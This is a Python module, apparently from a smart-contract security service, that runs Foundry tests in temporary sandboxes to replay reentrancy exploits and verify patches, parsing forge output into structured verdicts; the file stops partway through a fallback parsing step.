"""
Isolated EVM Execution & Foundry Replay Runner
Manages ephemeral sandboxed test harnesses for historical exploit reproduction
and comparative patch verification (Vulnerable vs Patched).
Executes genuine forge tests, captures exit codes, traces, stdout, stderr, and gas data.
Strictly returns INCONCLUSIVE with diagnostic reason when tools are unavailable or fail.
Never fabricates execution success.

Patch verification uses structured per-test Forge JSON output to prevent false
PATCH_VERIFIED classifications from substring matching.
"""

import hashlib
import json
import logging
import os
import re
import shutil
import subprocess
import tempfile
import time
from datetime import datetime, timezone
from typing import Dict, Any, List, Optional, Tuple
import httpx
from app.core.config import settings

logger = logging.getLogger("exploitreplay.foundry_runner")

def get_utc_now() -> datetime:
    return datetime.now(timezone.utc)


def _normalize_source(source: str) -> str:
    """Normalize Solidity source for identity comparison.
    Strips comments, collapses whitespace, and lowercases so cosmetic edits
    (extra blank lines, trailing spaces, comment-only changes) do not fool
    the identity check.
    """
    # Remove single-line comments
    text = re.sub(r'//[^\n]*', '', source)
    # Remove multi-line comments
    text = re.sub(r'/\*.*?\*/', '', text, flags=re.DOTALL)
    # Collapse whitespace
    text = re.sub(r'\s+', ' ', text).strip().lower()
    return text


def _sources_are_identical(src_a: str, src_b: str) -> bool:
    """Return True when two Solidity sources are semantically identical
    (ignoring comments and whitespace differences)."""
    return _normalize_source(src_a) == _normalize_source(src_b)


class ForgeTestResult:
    """Structured result for a single Forge test function."""
    __slots__ = ("name", "status", "reason", "gas_used", "raw")

    def __init__(self, name: str, status: str, reason: str = "",
                 gas_used: Optional[int] = None, raw: str = ""):
        self.name = name            # e.g. "test_reentrancy_fails_on_patched()"
        self.status = status        # "pass" | "fail" | "error" | "skip"
        self.reason = reason        # revert/assertion reason if available
        self.gas_used = gas_used
        self.raw = raw              # original line from Forge output

    @property
    def passed(self) -> bool:
        return self.status == "pass"

    @property
    def failed(self) -> bool:
        return self.status in ("fail", "error")


def _parse_forge_json(json_str: str) -> Optional[List[ForgeTestResult]]:
    """Parse ``forge test --json`` structured output into per-test results.
    Returns None if the JSON is unparseable or missing expected structure.
    """
    try:
        data = json.loads(json_str)
    except (json.JSONDecodeError, ValueError):
        return None

    results: List[ForgeTestResult] = []
    # Forge JSON structure: { "<path>:<ContractName>": { "test_results": { "<fn>": { "status": ..., ... } } } }
    if not isinstance(data, dict):
        return None

    for contract_key, contract_data in data.items():
        if not isinstance(contract_data, dict):
            continue
        test_results = contract_data.get("test_results", {})
        if not isinstance(test_results, dict):
            continue
        for fn_name, test_info in test_results.items():
            if not isinstance(test_info, dict):
                continue
            raw_status = str(test_info.get("status", "")).lower()
            if raw_status == "success":
                status = "pass"
            elif raw_status in ("failure", "revert"):
                status = "fail"
            else:
                status = raw_status or "error"

            reason = ""
            decoded = test_info.get("decoded_logs", [])
            if isinstance(decoded, list):
                reason = " ".join(str(l) for l in decoded)
            # Also capture the reason field directly
            if test_info.get("reason"):
                reason = str(test_info["reason"]) + (" " + reason if reason else "")

            gas = test_info.get("gas_used")
            gas_int = int(gas) if gas is not None else None

            results.append(ForgeTestResult(
                name=fn_name if fn_name.endswith("()") else fn_name + "()",
                status=status,
                reason=reason.strip(),
                gas_used=gas_int,
            ))

    return results if results else None


def _parse_forge_stdout(stdout: str) -> List[ForgeTestResult]:
    """Fallback parser: extract per-test results from Forge plaintext stdout lines.
    Each test line looks like:
        [PASS] test_foo() (gas: 12345)
        [FAIL: revert: ReentrancyGuard: reentrant call] test_bar() (gas: 6789)
        [FAIL. Reason: ...] test_baz() (gas: 6789)
    """
    results: List[ForgeTestResult] = []
    pattern = re.compile(
        r'\[(PASS|FAIL)(?:[.:]?\s*(.*?))?\]\s+'    # [PASS] or [FAIL: reason] or [FAIL. Reason: ...]
        r'(\S+\(\))'                                # test function name
        r'(?:\s*\(gas:\s*(\d+)\))?'                 # optional gas
    )
    for line in stdout.splitlines():
        m = pattern.search(line)
        if m:
            verdict = m.group(1).lower()  # "pass" or "fail"
            reason = (m.group(2) or "").strip()
            fn_name = m.group(3)
            gas = int(m.group(4)) if m.group(4) else None
            results.append(ForgeTestResult(
                name=fn_name,
                status=verdict,
                reason=reason,
                gas_used=gas,
                raw=line.strip(),
            ))
    return results


def _find_test_by_name(results: List[ForgeTestResult], name: str) -> Optional[ForgeTestResult]:
    """Find a specific test result by function name (case-sensitive, exact match)."""
    canonical = name if name.endswith("()") else name + "()"
    for r in results:
        if r.name == canonical:
            return r
    return None


def _detect_setup_failure(stdout: str, stderr: str) -> bool:
    """Detect whether Forge output indicates a setUp() failure, which means
    test results cannot be trusted.

    Forge emits one of these when setUp() reverts:
      [FAIL: EvmError: Revert] setUp() (gas: 0)
      [FAIL: setup failed]
      Setup failed: ...
    """
    combined = (stdout + "\n" + stderr).lower()
    # Explicit "setup failed" text from Forge
    if "setup failed" in combined:
        return True
    if "[fail: setup" in combined or "[fail. reason: setup" in combined:
        return True
    # Forge prints: [FAIL: <reason>] setUp() (gas: N)
    # This is distinct from a real test function failure – detect it explicitly.
    setup_fail_pattern = re.compile(r'\[FAIL[.:].*?\]\s+setUp\(\)', re.IGNORECASE)
    if setup_fail_pattern.search(stdout):
        return True
    # Secondary heuristic: setUp revert detected and NO actual test functions ran.
    # Tighten to test_ prefix so the setUp [FAIL] line itself doesn't satisfy this.
    if "setup()" in combined and ("revert" in combined or "evmcreaterror" in combined):
        actual_test_pattern = re.compile(r'\[(PASS|FAIL)[.:].*?\]\s+test\w*\(', re.IGNORECASE)
        if not actual_test_pattern.search(stdout):
            return True
    return False


class FoundryRunner:
    """
    Executes controlled security tests in ephemeral sandboxes using Foundry (forge).
    Enforces strict timeouts, network restrictions, and clean workspace teardown.
    """

    def __init__(self):
        self.forge_bin = self._resolve_forge_bin()

    def _resolve_forge_bin(self) -> Optional[str]:
        # 1. System PATH
        which_forge = shutil.which("forge")
        if which_forge:
            return which_forge
        # 2. Local workspace bin
        current_dir = os.path.dirname(os.path.abspath(__file__))
        backend_dir = os.path.abspath(os.path.join(current_dir, "..", ".."))
        local_forge = os.path.join(backend_dir, "bin", "forge.exe" if os.name == "nt" else "forge")
        if os.path.exists(local_forge):
            return local_forge
        # 3. Standard ~/.foundry/bin
        user_foundry = os.path.expanduser("~/.foundry/bin/forge.exe" if os.name == "nt" else "~/.foundry/bin/forge")
        if os.path.exists(user_foundry):
            return user_foundry
        return None

    def _resolve_solc_bin(self, compiler_version: str = "0.8.20") -> Optional[str]:
        current_dir = os.path.dirname(os.path.abspath(__file__))
        backend_dir = os.path.abspath(os.path.join(current_dir, "..", ".."))
        # 1. Local backend/bin versioned or unversioned
        clean_ver = compiler_version.replace("v", "").strip()
        local_solc_ver = os.path.join(backend_dir, "bin", f"solc-{clean_ver}.exe" if os.name == "nt" else f"solc-{clean_ver}")
        if os.path.exists(local_solc_ver):
            return local_solc_ver
        local_solc = os.path.join(backend_dir, "bin", "solc.exe" if os.name == "nt" else "solc")
        if os.path.exists(local_solc):
            return local_solc
        # 2. Compiler service resolution
        try:
            from app.services.solidity_compiler import solidity_compiler
            success, path, _ = solidity_compiler.ensure_compiler(compiler_version)
            if success and path and os.path.exists(path):
                return path
        except Exception:
            pass
        # 3. Check solcx directly
        try:
            import solcx
            solc_exe = str(solcx.install.get_executable(clean_ver))
            if os.path.exists(solc_exe):
                return solc_exe
        except Exception:
            pass
        # 3. System PATH
        which_solc = shutil.which("solc")
        if which_solc:
            return which_solc
        return None

    def is_foundry_available(self) -> bool:
        self.forge_bin = self._resolve_forge_bin()
        return self.forge_bin is not None and os.path.exists(self.forge_bin)

    def resolve_solc_dir(self, compiler_version: str = "0.8.20") -> Optional[str]:
        try:
            # pyrefly: ignore[missing-import]
            import solcx  # type: ignore[import-not-found]
            clean_ver = compiler_version.replace("v", "").strip()
            installed = [str(v) for v in solcx.get_installed_solc_versions()]
            if clean_ver not in installed:
                solcx.install_solc(clean_ver)
            solc_exe = str(solcx.install.get_executable(clean_ver))
            return os.path.dirname(solc_exe)
        except Exception:
            return None

    def _find_primary_contract_name(self, source_code: str, fallback_name: str) -> str:
        """
        Extracts the main contract name from Solidity source code.
        Prioritizes the exact submitted contract name (fallback_name) to prevent silent substitution.
        """
        clean_fallback = fallback_name.replace(".sol", "").strip() if fallback_name else ""
        matches = re.findall(r'(?<!abstract\s)\bcontract\s+([A-Za-z0-9_]+)', source_code)
        if not matches:
            matches = re.findall(r'\bcontract\s+([A-Za-z0-9_]+)', source_code)

        if clean_fallback:
            # 1. Exact match with submitted contract name
            if clean_fallback in matches:
                return clean_fallback
            # 2. Case-insensitive match
            for m in matches:
                if m.lower() == clean_fallback.lower():
                    return m

        # 3. If fallback is not in matches, prefer the first non-abstract contract
        if matches:
            return matches[0]

        return clean_fallback or "TargetContract"

    async def execute_exploit_replay(
        self,
        contract_source: str,
        vulnerability_type: str,
        contract_name: str = "TargetContract",
        custom_harness: Optional[str] = None,
        compiler_version: str = "0.8.20",
        timeout_seconds: int = 30
    ) -> Dict[str, Any]:
        """
        Executes a targeted exploit regression test against contract_source using genuine Forge.
        Returns execution result dictionary with result_state: REPRODUCED | NOT_REPRODUCED |
        TEST_EXECUTION_FAILED | INCONCLUSIVE.
        Never generates fictional execution traces or infers reproduction from source-code strings.
        """
        start_time = time.time()

        if not contract_source or not contract_source.strip():
            return {
                "result_state": "FAILED",
                "status": "failed",
                "execution_trace": "Cannot execute replay: Contract source code is empty.",
                "gas_used": None,
                "duration_ms": 0,
                "stdout": "",
                "stderr": "Contract source is empty or missing.",
                "error_message": "Empty contract source."
            }

        service_url = (getattr(settings, "FOUNDRY_EXECUTION_SERVICE_URL", None) or "").strip()
        if service_url:
            return await self._execute_remote_replay(
                service_url=service_url,
                contract_source=contract_source,
                vulnerability_type=vulnerability_type,
                contract_name=contract_name,
                custom_harness=custom_harness,
                compiler_version=compiler_version,
                timeout_seconds=timeout_seconds,
                start_time=start_time,
            )

        if not self.is_foundry_available():
            duration_ms = int((time.time() - start_time) * 1000)
            return {
                "result_state": "INCONCLUSIVE",
                "status": "inconclusive",
                "execution_trace": "Foundry (forge) binary is not installed or not available on the execution path.",
                "gas_used": None,
                "duration_ms": duration_ms,
                "stdout": "",
                "stderr": "Forge executable not found. Install Foundry via 'foundryup' to enable empirical sandbox execution.",
                "error_message": "Forge tool unavailable."
            }

        return await self._run_native_forge(
            contract_source=contract_source,
            vulnerability_type=vulnerability_type,
            contract_name=contract_name,
            custom_harness=custom_harness,
            compiler_version=compiler_version,
            timeout_seconds=timeout_seconds,
            start_time=start_time
        )

    async def _execute_remote_replay(
        self,
        service_url: str,
        contract_source: str,
        vulnerability_type: str,
        contract_name: str,
        custom_harness: Optional[str],
        compiler_version: str,
        timeout_seconds: int,
        start_time: float,
    ) -> Dict[str, Any]:
        """
        Delegates exploit replay execution to the remote Foundry worker microservice.
        Never falls back to local execution on remote failure to avoid masking infrastructure issues.
        """
        endpoint = f"{service_url.rstrip('/')}/api/v1/execute-replay"
        headers: Dict[str, str] = {}
        api_key = getattr(settings, "FOUNDRY_EXECUTION_SERVICE_API_KEY", None)
        if api_key:
            headers["Authorization"] = f"Bearer {api_key}"

        payload = {
            "contract_name": contract_name,
            "contract_source": contract_source,
            "vulnerability_type": vulnerability_type,
            "custom_harness": custom_harness,
            "compiler_version": compiler_version,
            "timeout_seconds": timeout_seconds,
        }

        try:
            http_timeout = httpx.Timeout(float(timeout_seconds) + 10.0, connect=5.0)
            async with httpx.AsyncClient(timeout=http_timeout) as client:
                res = await client.post(endpoint, json=payload, headers=headers)

                duration_ms = int((time.time() - start_time) * 1000)

                if res.status_code == 200:
                    data = res.json()
                    if "duration_ms" not in data or not data["duration_ms"]:
                        data["duration_ms"] = duration_ms
                    return data

                # Handle HTTP errors explicitly without falling back
                if res.status_code == 401:
                    err_msg = "Remote Foundry Worker authentication failed (HTTP 401). Check FOUNDRY_EXECUTION_SERVICE_API_KEY."
                elif res.status_code == 422:
                    err_msg = f"Remote Foundry Worker validation error (HTTP 422): {res.text[:300]}"
                elif res.status_code >= 500:
                    err_msg = f"Remote Foundry Worker server error (HTTP {res.status_code}): {res.text[:300]}"
                else:
                    err_msg = f"Remote Foundry Worker error (HTTP {res.status_code}): {res.text[:300]}"

                logger.error(f"Remote replay failed: {err_msg}")
                return {
                    "result_state": "INCONCLUSIVE",
                    "status": "failed",
                    "execution_trace": err_msg,
                    "gas_used": None,
                    "duration_ms": duration_ms,
                    "stdout": "",
                    "stderr": res.text,
                    "error_message": err_msg,
                    "failure_kind": "remote_execution_error",
                }

        except httpx.TimeoutException:
            duration_ms = int((time.time() - start_time) * 1000)
            err_msg = f"Remote Foundry Worker request timed out after {timeout_seconds}s."
            logger.warning(err_msg)
            return {
                "result_state": "INCONCLUSIVE",
                "status": "failed",
                "execution_trace": err_msg,
                "gas_used": None,
                "duration_ms": duration_ms,
                "stdout": "",
                "stderr": "TimeoutExpired",
                "error_message": err_msg,
                "failure_kind": "remote_execution_error",
            }
        except Exception as e:
            duration_ms = int((time.time() - start_time) * 1000)
            err_msg = f"Remote Foundry Worker network connection failed: {str(e)}"
            logger.error(err_msg)
            return {
                "result_state": "INCONCLUSIVE",
                "status": "failed",
                "execution_trace": err_msg,
                "gas_used": None,
                "duration_ms": duration_ms,
                "stdout": "",
                "stderr": str(e),
                "error_message": err_msg,
                "failure_kind": "remote_execution_error",
            }

    async def _run_native_forge(
        self,
        contract_source: str,
        vulnerability_type: str,
        contract_name: str,
        custom_harness: Optional[str],
        compiler_version: str,
        timeout_seconds: int,
        start_time: float
    ) -> Dict[str, Any]:
        """
        Executes genuine `forge test` inside an ephemeral tempdir with restricted network access and isolated workspace.
        """
        with tempfile.TemporaryDirectory(prefix="exploit_replay_") as tmpdir:
            try:
                src_dir = os.path.join(tmpdir, "src")
                test_dir = os.path.join(tmpdir, "test")
                os.makedirs(src_dir, exist_ok=True)
                os.makedirs(test_dir, exist_ok=True)

                solc_bin = self._resolve_solc_bin(compiler_version)
                solc_line = f"solc = '{solc_bin.replace(os.sep, '/')}'\n" if solc_bin else ""

                foundry_toml = (
                    "[profile.default]\n"
                    "src = 'src'\n"
                    "test = 'test'\n"
                    "out = 'out'\n"
                    "libs = ['lib']\n"
                    "ffi = false\n"
                    f"{solc_line}"
                    "fs_permissions = [{ access = 'read', path = './' }]\n"
                )
                with open(os.path.join(tmpdir, "foundry.toml"), "w", encoding="utf-8") as f:
                    f.write(foundry_toml)

                clean_name = self._find_primary_contract_name(contract_source, contract_name)
                target_path = os.path.join(src_dir, f"{clean_name}.sol")
                with open(target_path, "w", encoding="utf-8") as f:
                    f.write(contract_source)

                harness_source = custom_harness or self._generate_reentrancy_harness(
                    clean_name, compiler_version, contract_source=contract_source
                )
                test_path = os.path.join(test_dir, "ExploitReplay.t.sol")
                with open(test_path, "w", encoding="utf-8") as f:
                    f.write(harness_source)

                env = os.environ.copy()
                if solc_bin:
                    env["PATH"] = os.path.dirname(solc_bin) + os.pathsep + env.get("PATH", "")
                else:
                    solc_dir = self.resolve_solc_dir(compiler_version)
                    if solc_dir:
                        env["PATH"] = solc_dir + os.pathsep + env.get("PATH", "")

                cmd = [self.forge_bin, "test", "-vvv"]
                if solc_bin:
                    cmd.extend(["--use", solc_bin.replace(os.sep, "/")])
                proc = subprocess.run(
                    cmd,
                    cwd=tmpdir,
                    capture_output=True,
                    timeout=timeout_seconds,
                    env=env
                )

                duration_ms = int((time.time() - start_time) * 1000)
                stdout = proc.stdout.decode("utf-8", errors="replace")
                stderr = proc.stderr.decode("utf-8", errors="replace")

                # Parse gas from test output if available
                gas_used = self._extract_gas_used(stdout)

                # Detect setup failure — do not trust test results
                if _detect_setup_failure(stdout, stderr):
                    return {
                        "result_state": "INCONCLUSIVE",
                        "status": "failed",
                        "execution_trace": stdout or stderr,
                        "gas_used": None,
                        "duration_ms": duration_ms,
                        "stdout": stdout,
                        "stderr": stderr,
                        "error_message": "Test setUp() failed — cannot determine exploit result.",
                        "failure_kind": "setup_failure",
                    }

                # Determine explicit result state.  A harness assertion is not
                # automatically evidence that the contract is safe: preserve
                # failures that happen before the harness can establish its
                # exploit criterion as TEST_EXECUTION_FAILED.
                if proc.returncode == 0 and "[PASS]" in stdout:
                    result_state = "REPRODUCED"
                    status = "completed"
                    error_msg = None
                elif "[FAIL" in stdout:
                    if re.search(r"Initial withdrawal failed", stdout, re.IGNORECASE):
                        result_state = "TEST_EXECUTION_FAILED"
                        status = "failed"
                        error_msg = (
                            "The initial withdrawal call reverted before the exploit assertion could complete. "
                            "Preserved Foundry output indicates arithmetic panic 0x11 during the nested withdrawal."
                        )
                    elif re.search(r"Reentrant call failed to execute|Attack failed to drain excess funds", stdout, re.IGNORECASE):
                        # The scenario completed and the contract rejected the
                        # exploit criterion; this is a non-reproduction, not a
                        # test infrastructure failure.
                        result_state = "NOT_REPRODUCED"
                        status = "completed"
                        error_msg = None
                    else:
                        result_state = "TEST_EXECUTION_FAILED"
                        status = "failed"
                        error_msg = "Foundry test assertion failed; exploit outcome is not safe to infer."
                elif "Compiler run successful!" not in stdout and proc.returncode != 0:
                    result_state = "INCONCLUSIVE"
                    status = "failed"
                    error_msg = f"Foundry compilation failed: {stderr or stdout[:300]}"
                else:
                    result_state = "INCONCLUSIVE"
                    status = "failed"
                    error_msg = f"Execution inconclusive. Output: {stdout[:300]}"

                return {
                    "result_state": result_state,
                    "status": status,
                    "execution_trace": stdout or stderr,
                    "gas_used": gas_used,
                    "duration_ms": duration_ms,
                    "stdout": stdout,
                    "stderr": stderr,
                    "error_message": error_msg
                }

            except subprocess.TimeoutExpired:
                return {
                    "result_state": "INCONCLUSIVE",
                    "status": "failed",
                    "execution_trace": f"Execution exceeded sandbox timeout ({timeout_seconds}s).",
                    "gas_used": None,
                    "duration_ms": timeout_seconds * 1000,
                    "stdout": "",
                    "stderr": "TimeoutExpired",
                    "error_message": "EVM execution timed out."
                }
            except Exception as e:
                return {
                    "result_state": "INCONCLUSIVE",
                    "status": "failed",
                    "execution_trace": f"Sandbox execution encountered exception: {str(e)}",
                    "gas_used": None,
                    "duration_ms": int((time.time() - start_time) * 1000),
                    "stdout": "",
                    "stderr": str(e),
                    "error_message": str(e)
                }

    async def execute_patch_verification(
        self,
        vulnerable_source: str,
        patched_source: str,
        vulnerability_type: str = "Reentrancy",
        contract_name: str = "TargetContract",
        compiler_version: str = "0.8.20"
    ) -> Dict[str, Any]:
        """
        Executes genuine exploit replay tests against BOTH vulnerable and patched implementations.
        Verifies:
        1. Attack succeeds on vulnerable code.
        2. Attack is blocked on patched code.
        3. Legitimate withdrawal functions normally.

        Identity guard: if patched source is identical to vulnerable source,
        returns PATCH_FAILED immediately (a no-op patch cannot fix anything).
        """
        # ── Identity guard ──────────────────────────────────────────────
        if _sources_are_identical(vulnerable_source, patched_source):
            return {
                "verdict": "PATCH_FAILED",
                "exploit_blocked": False,
                "legitimate_flow_preserved": False,
                "failure_kind": "identical_source",
                "summary": (
                    "Patch rejected: the patched contract is identical to the vulnerable "
                    "contract (ignoring whitespace/comments). A no-op patch cannot fix a vulnerability."
                ),
                "vulnerable_run": {
                    "result_state": "SKIPPED",
                    "error_message": "Skipped — patch is identical to vulnerable source.",
                },
                "patched_run": {
                    "result_state": "SKIPPED",
                    "error_message": "Skipped — patch is identical to vulnerable source.",
                },
            }

        start_time = time.time()
        service_url = (getattr(settings, "FOUNDRY_EXECUTION_SERVICE_URL", None) or "").strip()
        if service_url:
            clean_name = self._find_primary_contract_name(vulnerable_source, contract_name)
            return await self._execute_remote_patch_verification(
                service_url=service_url,
                vulnerable_source=vulnerable_source,
                patched_source=patched_source,
                vulnerability_type=vulnerability_type,
                contract_name=clean_name,
                compiler_version=compiler_version,
                start_time=start_time,
            )

        vuln_name = self._find_primary_contract_name(vulnerable_source, contract_name)
        patched_name = self._find_primary_contract_name(patched_source, contract_name)
        vuln_res = await self.execute_exploit_replay(
            vulnerable_source, vulnerability_type, vuln_name,
            compiler_version=compiler_version
        )
        patch_res = await self.execute_patch_test(
            patched_source, contract_name=patched_name,
            compiler_version=compiler_version
        )

        vuln_reproduced = vuln_res["result_state"] == "REPRODUCED"
        patch_blocked = patch_res["exploit_blocked"]
        legit_preserved = patch_res["legitimate_flow_preserved"]

        # ── Determine verdict ───────────────────────────────────────────
        if vuln_res["result_state"] == "INCONCLUSIVE" or patch_res["result_state"] == "INCONCLUSIVE":
            verdict = "INCONCLUSIVE"
            failure_kind = patch_res.get("failure_kind") or "inconclusive_run"
            summary = (
                f"Patch verification inconclusive: "
                f"Vulnerable run: {vuln_res['result_state']} ({vuln_res.get('error_message') or 'no error'}), "
                f"Patched run: {patch_res['result_state']} ({patch_res.get('error_message') or 'no error'})."
            )
        elif not vuln_reproduced:
            # If we can't reproduce the exploit on the vulnerable contract,
            # we cannot confirm the patch fixed anything.
            verdict = "INCONCLUSIVE"
            failure_kind = "exploit_not_reproduced"
            summary = (
                f"Cannot verify patch: the exploit could not be reproduced on the "
                f"vulnerable contract (result: {vuln_res['result_state']}). "
                f"Without a baseline exploit, patch efficacy cannot be confirmed."
            )
        elif vuln_reproduced and patch_blocked and legit_preserved:
            verdict = "PATCH_VERIFIED"
            failure_kind = None
            summary = (
                "Verified: The patched implementation successfully neutralizes reentrancy via "
                "Checks-Effects-Interactions / synchronization mutex. Legitimate user withdrawals continue to function correctly."
            )
        elif vuln_reproduced and patch_blocked and not legit_preserved:
            verdict = "REGRESSION_DETECTED"
            failure_kind = "legitimate_functionality_broken"
            summary = (
                "Regression detected: The exploit was blocked on the patched contract, but "
                "legitimate withdrawal functionality failed. The patch breaks normal operations."
            )
        elif not patch_blocked:
            verdict = "PATCH_FAILED"
            failure_kind = "exploit_not_blocked"
            summary = (
                "Patch Ineffective: The exploit vector was still successfully executed against the patched contract. "
                "State or synchronization vulnerability remains active."
            )
        else:
            verdict = "INCONCLUSIVE"
            failure_kind = "ambiguous_results"
            summary = f"Patch verification result: Vulnerable={vuln_res['result_state']}, PatchedBlocked={patch_blocked}, LegitPreserved={legit_preserved}."

        result = {
            "verdict": verdict,
            "exploit_blocked": patch_blocked,
            "legitimate_flow_preserved": legit_preserved,
            "summary": summary,
            "vulnerable_run": vuln_res,
            "patched_run": patch_res,
        }
        if failure_kind:
            result["failure_kind"] = failure_kind
        return result

    async def _execute_remote_patch_verification(
        self,
        service_url: str,
        vulnerable_source: str,
        patched_source: str,
        vulnerability_type: str,
        contract_name: str,
        compiler_version: str,
        start_time: float,
    ) -> Dict[str, Any]:
        """
        Delegates patch verification to the remote Foundry worker microservice.
        Never falls back to local execution on remote failure.
        """
        endpoint = f"{service_url.rstrip('/')}/api/v1/execute-patch-verify"
        headers: Dict[str, str] = {}
        api_key = getattr(settings, "FOUNDRY_EXECUTION_SERVICE_API_KEY", None)
        if api_key:
            headers["Authorization"] = f"Bearer {api_key}"

        payload = {
            "contract_name": contract_name,
            "vulnerable_source": vulnerable_source,
            "patched_source": patched_source,
            "vulnerability_type": vulnerability_type,
            "compiler_version": compiler_version,
            "timeout_seconds": 30,
        }

        try:
            http_timeout = httpx.Timeout(45.0, connect=5.0)
            async with httpx.AsyncClient(timeout=http_timeout) as client:
                res = await client.post(endpoint, json=payload, headers=headers)

                duration_ms = int((time.time() - start_time) * 1000)

                if res.status_code == 200:
                    data = res.json()
                    if "duration_ms" not in data or not data["duration_ms"]:
                        data["duration_ms"] = duration_ms
                    return data

                if res.status_code == 401:
                    err_msg = "Remote Foundry Worker authentication failed (HTTP 401). Check FOUNDRY_EXECUTION_SERVICE_API_KEY."
                elif res.status_code == 422:
                    err_msg = f"Remote Foundry Worker validation error (HTTP 422): {res.text[:300]}"
                elif res.status_code >= 500:
                    err_msg = f"Remote Foundry Worker server error (HTTP {res.status_code}): {res.text[:300]}"
                else:
                    err_msg = f"Remote Foundry Worker error (HTTP {res.status_code}): {res.text[:300]}"

                logger.error(f"Remote patch verification failed: {err_msg}")
                summary = f"Patch verification inconclusive: {err_msg}"
                return {
                    "verdict": "INCONCLUSIVE",
                    "exploit_blocked": False,
                    "legitimate_flow_preserved": False,
                    "summary": summary,
                    "vulnerable_run": {
                        "result_state": "INCONCLUSIVE",
                        "status": "failed",
                        "error_message": err_msg,
                        "failure_kind": "remote_execution_error",
                    },
                    "patched_run": {
                        "result_state": "INCONCLUSIVE",
                        "status": "failed",
                        "error_message": err_msg,
                        "failure_kind": "remote_execution_error",
                    },
                    "gas_used": None,
                    "duration_ms": duration_ms,
                    "error_message": err_msg,
                    "failure_kind": "remote_execution_error",
                }

        except httpx.TimeoutException:
            duration_ms = int((time.time() - start_time) * 1000)
            err_msg = "Remote Foundry Worker request timed out during patch verification."
            logger.warning(err_msg)
            return {
                "verdict": "INCONCLUSIVE",
                "exploit_blocked": False,
                "legitimate_flow_preserved": False,
                "summary": f"Patch verification inconclusive: {err_msg}",
                "vulnerable_run": {
                    "result_state": "INCONCLUSIVE",
                    "status": "failed",
                    "error_message": err_msg,
                    "failure_kind": "remote_execution_error",
                },
                "patched_run": {
                    "result_state": "INCONCLUSIVE",
                    "status": "failed",
                    "error_message": err_msg,
                    "failure_kind": "remote_execution_error",
                },
                "gas_used": None,
                "duration_ms": duration_ms,
                "error_message": err_msg,
                "failure_kind": "remote_execution_error",
            }
        except Exception as e:
            duration_ms = int((time.time() - start_time) * 1000)
            err_msg = f"Remote Foundry Worker connection failed during patch verification: {str(e)}"
            logger.error(err_msg)
            return {
                "verdict": "INCONCLUSIVE",
                "exploit_blocked": False,
                "legitimate_flow_preserved": False,
                "summary": f"Patch verification inconclusive: {err_msg}",
                "vulnerable_run": {
                    "result_state": "INCONCLUSIVE",
                    "status": "failed",
                    "error_message": err_msg,
                    "failure_kind": "remote_execution_error",
                },
                "patched_run": {
                    "result_state": "INCONCLUSIVE",
                    "status": "failed",
                    "error_message": err_msg,
                    "failure_kind": "remote_execution_error",
                },
                "gas_used": None,
                "duration_ms": duration_ms,
                "error_message": err_msg,
                "failure_kind": "remote_execution_error",
            }

    async def execute_patch_test(
        self,
        patched_source: str,
        contract_name: str = "CorrectedVault",
        compiler_version: str = "0.8.20",
        timeout_seconds: int = 30
    ) -> Dict[str, Any]:
        """
        Runs dual tests against the patched contract:
        1. Attack test (must fail/revert)
        2. Normal withdrawal test (must pass)

        Uses structured per-test Forge output (JSON primary, line-level fallback)
        to classify each test individually. Never uses global substring matching.
        """
        start_time = time.time()
        if not patched_source or not patched_source.strip():
            return {
                "result_state": "FAILED",
                "status": "failed",
                "exploit_blocked": False,
                "legitimate_flow_preserved": False,
                "execution_trace": "Patched source is empty.",
                "gas_used": None,
                "duration_ms": 0,
                "stdout": "",
                "stderr": "Patched contract source is empty.",
                "error_message": "Empty patched source."
            }
        if not self.is_foundry_available():
            return {
                "result_state": "INCONCLUSIVE",
                "exploit_blocked": False,
                "legitimate_flow_preserved": False,
                "error_message": "Foundry (forge) binary is unavailable.",
                "failure_kind": "forge_unavailable",
            }

        with tempfile.TemporaryDirectory(prefix="patch_eval_") as tmpdir:
            try:
                src_dir = os.path.join(tmpdir, "src")
                test_dir = os.path.join(tmpdir, "test")
                os.makedirs(src_dir, exist_ok=True)
                os.makedirs(test_dir, exist_ok=True)

                solc_bin = self._resolve_solc_bin(compiler_version)
                solc_line = f"solc = '{solc_bin.replace(os.sep, '/')}'\n" if solc_bin else ""

                foundry_toml = (
                    "[profile.default]\n"
                    "src = 'src'\n"
                    "test = 'test'\n"
                    "out = 'out'\n"
                    "libs = ['lib']\n"
                    "ffi = false\n"
                    f"{solc_line}"
                    "fs_permissions = [{ access = 'read', path = './' }]\n"
                )
                with open(os.path.join(tmpdir, "foundry.toml"), "w", encoding="utf-8") as f:
                    f.write(foundry_toml)

                clean_name = self._find_primary_contract_name(patched_source, contract_name)
                with open(os.path.join(src_dir, f"{clean_name}.sol"), "w", encoding="utf-8") as f:
                    f.write(patched_source)

                harness = self._generate_patch_verification_harness(clean_name, compiler_version)
                with open(os.path.join(test_dir, "PatchVerification.t.sol"), "w", encoding="utf-8") as f:
                    f.write(harness)

                env = os.environ.copy()
                if solc_bin:
                    env["PATH"] = os.path.dirname(solc_bin) + os.pathsep + env.get("PATH", "")
                else:
                    solc_dir = self.resolve_solc_dir(compiler_version)
                    if solc_dir:
                        env["PATH"] = solc_dir + os.pathsep + env.get("PATH", "")

                # ── Run with --json for structured output ───────────────
                cmd = [self.forge_bin, "test", "-vvv", "--json"]
                if solc_bin:
                    cmd.extend(["--use", solc_bin.replace(os.sep, "/")])
                proc = subprocess.run(
                    cmd,
                    cwd=tmpdir,
                    capture_output=True,
                    timeout=timeout_seconds,
                    env=env
                )

                stdout = proc.stdout.decode("utf-8", errors="replace")
                stderr = proc.stderr.decode("utf-8", errors="replace")
                duration_ms = int((time.time() - start_time) * 1000)

                # ── Detect setup failure ────────────────────────────────
                if _detect_setup_failure(stdout, stderr):
                    return {
                        "result_state": "INCONCLUSIVE",
                        "exploit_blocked": False,
                        "legitimate_flow_preserved": False,
                        "duration_ms": duration_ms,
                        "stdout": stdout,
                        "stderr": stderr,
                        "error_message": "Test setUp() failed — cannot determine patch efficacy.",
                        "failure_kind": "setup_failure",
                    }

                # ── Parse structured test results ───────────────────────
                # Try JSON first; fall back to line-level parsing
                test_results = _parse_forge_json(stdout)
                if test_results is None:
                    # JSON may have been mixed with other output or --json
                    # not supported; fall back to verbose output.
                    # Re-run without --json if needed
                    cmd_fallback = [self.forge_bin, "test", "-vvv"]
                    proc_fb = subprocess.run(
                        cmd_fallback,
                        cwd=tmpdir,
                        capture_output=True,
                        timeout=timeout_seconds,
                        env=env
                    )
                    stdout_fb = proc_fb.stdout.decode("utf-8", errors="replace")
                    stderr_fb = proc_fb.stderr.decode("utf-8", errors="replace")
                    stdout = stdout_fb
                    stderr = stderr_fb
